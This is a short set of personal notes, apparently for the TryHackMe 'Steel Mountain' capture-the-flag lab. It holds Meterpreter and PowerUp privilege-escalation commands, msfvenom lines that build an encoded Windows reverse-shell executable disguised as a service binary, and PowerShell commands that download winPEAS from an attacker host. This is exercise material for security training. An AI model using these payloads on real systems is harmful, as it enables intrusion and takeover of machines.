# With Metasploit

* https://blog.razrsec.uk/steel-mountain-walkthrough/
* https://medium.com/@ratiros01/tryhackme-steel-mountain-2ab2353cb302

```
upload shell_path/shell_name
load powershell
powershell_shell
. .\PowerUp.ps1
Invoke-AllChecks
```

`msfvenom -p windows/shell_reverse_tcp LHOST=10.10.22.145 LPORT=4443 -e x86/shikata_ga_nai -f exe -o ASCService.exe`



# Without Metasploit





# Others
Shikata Ga Nai
https://security.stackexchange.com/questions/130256/what-is-shikata-ga-nai

Netcat
https://www.varonis.com/blog/netcat-commands/


working:


powershell -c "Invoke-WebRequest -Uri http://10.4.3.98:8910/winPEAS.exe" -OutFile winPEAS.exe 
powershell -c "Invoke-WebRequest -OutFile winPEAS.exe http://10.4.3.98:8910/winPEAS.exe"
powershell -c wget "http://10.4.3.98/winPEAS.exe" -outfile "winPEAS.exe"



MSFVenom

msfvenom -p windows/shell_reverse_tcp LHOST=10.4.3.98 LPORT=1234 -f exe -o ASCService.exe